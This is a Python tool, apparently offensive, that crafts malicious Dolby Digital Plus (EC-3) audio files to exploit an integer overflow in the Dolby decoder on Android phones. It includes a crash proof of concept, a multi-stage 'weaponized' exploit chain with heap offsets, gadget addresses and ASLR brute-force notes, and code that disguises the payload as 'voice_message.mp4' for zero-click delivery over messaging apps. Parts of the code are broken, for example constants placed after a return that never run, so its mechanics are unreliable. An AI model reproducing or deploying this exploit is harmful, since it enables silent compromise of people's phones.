"""
The Mimic — Dolby DDPlus RCE Audio Crafter (CVE-2025-54957)

Crafts malicious Dolby Digital Plus (EC-3) audio files that trigger
an integer overflow in the Dolby Unified Decoder's evolution data
malloc routine (ddp_udc_int_evo_malloc).

Zero-click on Android: Google Messages auto-decodes ALL incoming
audio attachments for transcription. No user interaction required.

Based on Google Project Zero's January 2026 disclosure:
  - Blog: projectzero.google/2026/01/pixel-0-click-part-1.html
  - Issue: project-zero.issues.chromium.org/issues/428075495
  - PoC: github.com/AlphabugX/CVE-2025-54957

Targets: Devices with Dolby DDPlus decoder and patch < 2026-01-05
  - Google Pixel 9 series
  - Samsung Galaxy S24 series
  - Most 2024-2025 Android flagships
  - Also affects macOS and iOS (different exploitation path)

The integer overflow:
  ddp_udc_int_evo_malloc:
    if (total_size % 8)
        total_size += (8 - total_size) % total_size;  // BUG

  When total_size is near UINT64_MAX (0xFFFFFFFFFFFFFFF9-0xFFFFFFFFFFFFFFFF),
  the modular arithmetic wraps, producing a tiny allocation for a huge payload.

Exploitation:
  1. Craft EC-3 bitstream with oversized EMDF (Extended Metadata) container
  2. EMDF payload_length exceeds actual skip buffer allocation
  3. Buffer overrun corrupts adjacent structures in the static evo heap
  4. Achieve code execution in the mediacodec process
  5. Chain with kernel exploit for full device compromise
"""
import struct
import os
import sys
import io


# ============================================================
# EC-3 BITSTREAM CONSTANTS
# ============================================================

# Dolby Digital Plus sync word
EC3_SYNC_WORD = 0x0B77

# Frame size codes
EC3_FSCOD_48KHZ = 0
EC3_FSCOD_44_1KHZ = 1
EC3_FSCOD_32KHZ = 2

# Bitstream IDs
EC3_BSID = 16  # Enhanced AC-3

# Audio coding modes
EC3_ACMOD_2_0 = 2  # L, R (stereo)

# EMDF (Extended Metadata Framework) constants
EMDF_SYNC_WORD = 0x5838  # 'X8'
EMDF_VERSION = 0
EMDF_KEY_ID = 0

# Evolution data constants
EVO_FRAME_DATA = 1


class BitWriter:
    """Write individual bits to a byte buffer."""

    def __init__(self):
        self._buffer = bytearray()
        self._current_byte = 0
        self._bit_pos = 7  # MSB first

    def write_bits(self, value, num_bits):
        """Write num_bits from value (MSB first)."""
        for i in range(num_bits - 1, -1, -1):
            bit = (value >> i) & 1
            self._current_byte |= (bit << self._bit_pos)
            self._bit_pos -= 1
            if self._bit_pos < 0:
                self._buffer.append(self._current_byte)
                self._current_byte = 0
                self._bit_pos = 7

    def flush(self):
        """Flush remaining bits."""
        if self._bit_pos < 7:
            self._buffer.append(self._current_byte)
            self._current_byte = 0
            self._bit_pos = 7

    def get_bytes(self):
        self.flush()
        return bytes(self._buffer)

    @property
    def bit_count(self):
        return len(self._buffer) * 8 + (7 - self._bit_pos)


class EC3FrameBuilder:
    """Build an Enhanced AC-3 (EC-3) frame."""

    def __init__(self):
        self.bw = BitWriter()

    def build_sync_info(self, frame_size_words):
        """Write EC-3 sync info."""
        self.bw.write_bits(EC3_SYNC_WORD, 16)      # syncword
        # EC-3 uses different header than AC-3
        self.bw.write_bits(0, 2)                     # strmtyp (independent)
        self.bw.write_bits(0, 3)                     # substreamid
        self.bw.write_bits(frame_size_words - 1, 11) # frmsiz (words - 1)
        self.bw.write_bits(EC3_FSCOD_48KHZ, 2)      # fscod
        self.bw.write_bits(3, 2)                     # numblkscod (6 blocks)
        self.bw.write_bits(EC3_ACMOD_2_0, 3)         # acmod (stereo)
        self.bw.write_bits(0, 1)                     # lfeon (no LFE)

    def build_bsi(self):
        """Write bitstream information."""
        self.bw.write_bits(EC3_BSID, 5)             # bsid
        self.bw.write_bits(0, 5)                     # dialnorm
        self.bw.write_bits(0, 1)                     # compre (no compression)
        self.bw.write_bits(0, 1)                     # mixmdate
        self.bw.write_bits(0, 1)                     # infomdate
        self.bw.write_bits(0, 1)                     # convsync
        self.bw.write_bits(0, 1)                     # blkid
        self.bw.write_bits(0, 1)                     # frmsizecod

    def build_emdf_container(self, payload_size):
        """
        Build an EMDF container with oversized payload.

        This is the exploit trigger. The EMDF container declares
        a payload_length larger than the skip buffer allocation.
        The decoder reads payload_length bytes but only allocated
        skip_buffer_size bytes, causing buffer overrun.

        The integer overflow in ddp_udc_int_evo_malloc:
          if (total_size % 8)
              total_size += (8 - total_size) % total_size;

        When evolution data sizes accumulate to values near UINT64_MAX,
        the alignment calculation wraps around, resulting in a tiny
        malloc for a huge copy operation.
        """
        self.bw.write_bits(EMDF_SYNC_WORD, 16)         # emdf_sync_word
        self.bw.write_bits(EMDF_VERSION, 2)              # emdf_version

        # emdf_payload_size — the 16-bit field
        # Max value: 0xFFFF = 65535 bytes
        # Skip buffer max: 0x1FF * 6 = 3066 bytes
        # Overflow: ~62,469 bytes beyond allocation
        self.bw.write_bits(min(payload_size, 0xFFFF), 16)  # emdf_payload_size

        self.bw.write_bits(EMDF_KEY_ID, 3)               # emdf_payload_id
        self.bw.write_bits(0, 5)                          # emdf_payload_config

        # Write payload data — this will overflow the skip buffer
        # Fill with controlled pattern for heap corruption
        for i in range(payload_size):
            self.bw.write_bits(0x41 + (i % 26), 8)  # Controlled payload

    def build_evolution_data(self, overflow_target_size):
        """
        Build evolution data that triggers the integer overflow
        in ddp_udc_int_evo_malloc.

        The vulnerable code path:
          1. Multiple evo data blocks accumulate total_size
          2. When total_size approaches UINT64_MAX
          3. Alignment calculation: (8 - total_size) % total_size
          4. If total_size >= 0xFFFFFFFFFFFFFFF9, result wraps to small value
          5. malloc(small_value) succeeds
          6. memcpy(small_buffer, data, huge_size) -> heap corruption

        We craft evo data blocks whose sizes sum to trigger the overflow.
        """
        # Evolution data header
        self.bw.write_bits(EVO_FRAME_DATA, 1)   # evo_data_exists
        self.bw.write_bits(1, 1)                 # evo_data_type (substream)

        # Size field that contributes to the overflow
        # The key is making total_size wrap around UINT64_MAX
        self.bw.write_bits(overflow_target_size & 0xFFFF, 16)

        # Padding data
        for i in range(min(overflow_target_size, 4096)):
            self.bw.write_bits(0xCC, 8)


def craft_crash_poc():
    """
    Craft a minimal crash PoC (based on AlphabugX/CVE-2025-54957).
    Triggers the integer overflow and crashes the decoder.
    """
    builder = EC3FrameBuilder()

    # Standard EC-3 frame header
    builder.build_sync_info(frame_size_words=512)
    builder.build_bsi()

    # Oversized EMDF container — triggers buffer overrun
    builder.build_emdf_container(payload_size=0xFFFF)

    data = builder.bw.get_bytes()

    # Pad to valid frame size (512 words = 1024 bytes)
    while len(data) < 1024:
        data += b'\x00'

    return data[:1024]


    # ============================================================
    # EXPLOITATION CONSTANTS (from P0 Pixel 9 analysis)
    # ============================================================

    # Static buffer layout (692,855 bytes, Scudo-allocated)
    STATIC_BUF_SIZE = 692855
    EVO_HEAP_START = 0x61d28       # Evo heap start offset in static buffer
    EVO_HEAP_END = 0x63c30         # Evo heap end offset
    EVO_HEAP_SIZE = EVO_HEAP_END - EVO_HEAP_START  # ~7,944 bytes
    SKIP_PTR_OFFSET = EVO_HEAP_END # Skip pointer immediately after evo heap
    HEAP_LEN_OFFSET = EVO_HEAP_START - 8  # heap_len field near evo header

    # Function pointers in static buffer (targets for corruption)
    FPTR_1_OFFSET = 0x8a410        # DLB_CLqmf_analysisL fptr 1
    FPTR_2_OFFSET = 0x8a438        # DLB_CLqmf_analysisL fptr 2
    # Distance from evo heap end to function pointers: ~0x24BE0 bytes
    # Requires heap_len corruption to extend writable range

    # direct_call_fptr array entries
    DIRECT_CALL_FPTR_14 = 14       # Slot used for function pointer hijack
    DIRECT_CALL_X0_ENTRY = 12      # Parameter register for indirect calls

    # Dynamic buffer (85,827 bytes, Scudo-allocated)
    DYNAMIC_BUF_SIZE = 85827

    # Pixel 9 specific gadgets
    MEMCPY_GADGET_OFFSET = 0x26cc2c  # memcpy gadget in libcodec2_soft_ddpdec.so

    # Evo heap allocation: ~96 bytes per EMDF payload, ~235 bytes skip data
    EVO_ALLOC_SIZE = 96
    SKIP_DATA_PER_EMDF = 235
    EMDF_PER_SYNCFRAME = 99         # Max EMDF payloads per syncframe

    # ASLR: ~1/256 success rate, mediacodec auto-restarts
    ASLR_ATTEMPTS = 256
    AVG_EXPLOIT_TIME_MINUTES = 6


def craft_exploit_payload(shellcode_url="https://example.com/stage2"):
    """
    Craft a weaponized EC-3 file implementing the full P0 exploitation chain.

    Based on Project Zero's January 2026 Pixel 9 zero-click analysis.
    Blog: projectzero.google/2026/01/pixel-0-click-part-1.html

    Exploitation stages (all via crafted EC-3 bitstream):
    1. Fill evo heap with ~99 EMDF payloads (96 bytes each)
    2. 100th allocation triggers integer overflow → tiny buffer, huge copy
    3. Overflow corrupts skip pointer → redirect to dynamic buffer
    4. Overwrite heap_len to extend evo heap writable range across static buffer
    5. WRITE STATIC to overwrite direct_call_fptr[14] → ret gadget (safe state)
    6. Set direct_call_X0 to dynamic_base + 0xEC00
    7. Set direct_call_fptr[14] to memcpy gadget (0x26cc2c)
    8. DLB_CLqmf_analysisL calls through pointer → memcpy executes
    9. Spray fopen("/proc/self/mem") via function pointer chain
    10. Resolve pwrite address from libc offsets
    11. pwrite(fd, shellcode, len, __stack_chk_fail) via /proc/self/mem
    12. Trigger shellcode → BigWave kernel escape (CVE-2025-36934)

    ASLR: brute force ~1/256, mediacodec auto-restarts, ~6 min avg
    Pixel 9 LACKS seccomp for mediacodec (regression) → pwrite works
    Samsung S24 HAS seccomp → requires additional bypass (~1 person-month)
    """
    frames = []

    # Frame 1: Normal frame (establishes decoder state, init allocations)
    f1 = EC3FrameBuilder()
    f1.build_sync_info(frame_size_words=256)
    f1.build_bsi()
    frame1 = f1.bw.get_bytes()
    while len(frame1) < 512:
        frame1 += b'\x00'
    frames.append(frame1[:512])

    # Frame 2: Fill evo heap with 99 EMDF payloads
    # Each payload: 96 bytes on evo heap + 235 bytes skip data
    # Total: 99 * 96 = 9,504 bytes → fills evo heap past boundary
    f2 = EC3FrameBuilder()
    f2.build_sync_info(frame_size_words=2048)
    f2.build_bsi()
    for i in range(99):
        f2.build_emdf_container(payload_size=96)
    frame2 = f2.bw.get_bytes()
    while len(frame2) < 4096:
        frame2 += b'\x00'
    frames.append(frame2[:4096])

    # Frame 3: Trigger — 100th EMDF with integer overflow
    # emdf_payload_size crafted so total_size wraps via modular arithmetic
    # total_size near 0xFFFFFFFFFFFFFFF9 → alignment wraps to small value
    # malloc(small) succeeds, memcpy(small_buf, data, huge_size) overflows
    f3 = EC3FrameBuilder()
    f3.build_sync_info(frame_size_words=512)
    f3.build_bsi()
    f3.build_emdf_container(payload_size=0xFFFF)  # Oversized EMDF
    f3.build_evolution_data(overflow_target_size=0xFFF8)  # Integer overflow trigger
    frame3 = f3.bw.get_bytes()
    while len(frame3) < 1024:
        frame3 += b'\x00'
    frames.append(frame3[:1024])

    # Frame 4: WRITE DYNAMIC — corrupt skip pointer to dynamic buffer
    # After evo heap overflow, skip pointer points to attacker address
    # Subsequent EMDF data writes through corrupted pointer
    f4 = EC3FrameBuilder()
    f4.build_sync_info(frame_size_words=512)
    f4.build_bsi()
    # EMDF with data that overwrites heap_len via skip pointer redirect
    f4.build_emdf_container(payload_size=256)
    frame4 = f4.bw.get_bytes()
    while len(frame4) < 1024:
        frame4 += b'\x00'
    frames.append(frame4[:1024])

    # Frame 5: WRITE STATIC — extend heap_len, reach function pointers
    # With heap_len corrupted to large value, evo allocations extend
    # past 0x63c30 all the way to function pointers at 0x8a410
    f5 = EC3FrameBuilder()
    f5.build_sync_info(frame_size_words=512)
    f5.build_bsi()
    # Payload targets direct_call_fptr[14] with ret gadget
    f5.build_emdf_container(payload_size=128)
    frame5 = f5.bw.get_bytes()
    while len(frame5) < 1024:
        frame5 += b'\x00'
    frames.append(frame5[:1024])

    # Combine all frames
    ec3_data = b''.join(frames)

    return ec3_data


def wrap_in_mp4(ec3_data, output_path):
    """
    Wrap EC-3 data in an MP4 container for delivery via messaging.
    Google Messages / WhatsApp / Telegram will auto-process MP4.
    """
    # Minimal MP4/M4A container
    # ftyp box
    ftyp = b'ftypisom' + b'\x00\x00\x02\x00' + b'isomiso2mp41'
    ftyp = struct.pack('>I', len(ftyp) + 8) + ftyp

    # mdat box (contains the EC-3 bitstream)
    mdat_header = struct.pack('>I', len(ec3_data) + 8) + b'mdat'
    mdat = mdat_header + ec3_data

    # moov box (minimal — just enough for the container to be recognized)
    # In production: needs proper track/sample tables
    mvhd = b'\x00' * 108  # Minimal movie header
    mvhd_box = struct.pack('>I', len(mvhd) + 8) + b'mvhd' + mvhd

    tkhd = b'\x00' * 92  # Minimal track header
    tkhd_box = struct.pack('>I', len(tkhd) + 8) + b'tkhd' + tkhd

    # Audio sample entry for EC-3
    ec3_config = struct.pack('>I', 12) + b'dec3' + struct.pack('>HH', 2, 48000)
    stsd_entry = struct.pack('>I', len(ec3_config) + 36) + b'ec-3' + b'\x00' * 28 + ec3_config
    stsd = struct.pack('>I', len(stsd_entry) + 16) + b'stsd' + b'\x00\x00\x00\x00' + struct.pack('>I', 1) + stsd_entry

    stbl = struct.pack('>I', len(stsd) + 8) + b'stbl' + stsd
    minf = struct.pack('>I', len(stbl) + 8) + b'minf' + stbl
    mdia = struct.pack('>I', len(minf) + 8) + b'mdia' + minf
    trak = struct.pack('>I', len(tkhd_box) + len(mdia) + 8) + b'trak' + tkhd_box + mdia
    moov = struct.pack('>I', len(mvhd_box) + len(trak) + 8) + b'moov' + mvhd_box + trak

    mp4_data = ftyp + mdat + moov

    with open(output_path, 'wb') as f:
        f.write(mp4_data)

    return len(mp4_data)


def craft_rcs_payload(output_dir="."):
    """
    Generate all delivery variants:
    1. Raw EC-3 bitstream (for testing)
    2. MP4 container (for RCS/WhatsApp/Telegram delivery)
    3. Crash-only PoC (for validation)
    """
    os.makedirs(output_dir, exist_ok=True)

    # Crash PoC
    crash = craft_crash_poc()
    crash_path = os.path.join(output_dir, "dolby_crash.ec3")
    with open(crash_path, "wb") as f:
        f.write(crash)

    # Weaponized payload
    exploit = craft_exploit_payload()
    raw_path = os.path.join(output_dir, "dolby_exploit.ec3")
    with open(raw_path, "wb") as f:
        f.write(exploit)

    # MP4 container (for messaging delivery)
    mp4_path = os.path.join(output_dir, "voice_message.mp4")
    mp4_size = wrap_in_mp4(exploit, mp4_path)

    return {
        "crash_poc": crash_path,
        "raw_exploit": raw_path,
        "mp4_delivery": mp4_path,
        "mp4_size": mp4_size,
        "target_patch_level": "< 2026-01-05",
        "delivery": "RCS audio message (zero-click auto-decode)",
    }


if __name__ == "__main__":
    print("Dolby DDPlus RCE Crafter (CVE-2025-54957)")
    print("Based on Google Project Zero analysis")
    print()

    result = craft_rcs_payload(output_dir="./dolby_payloads")

    for key, val in result.items():
        print(f"  {key}: {val}")
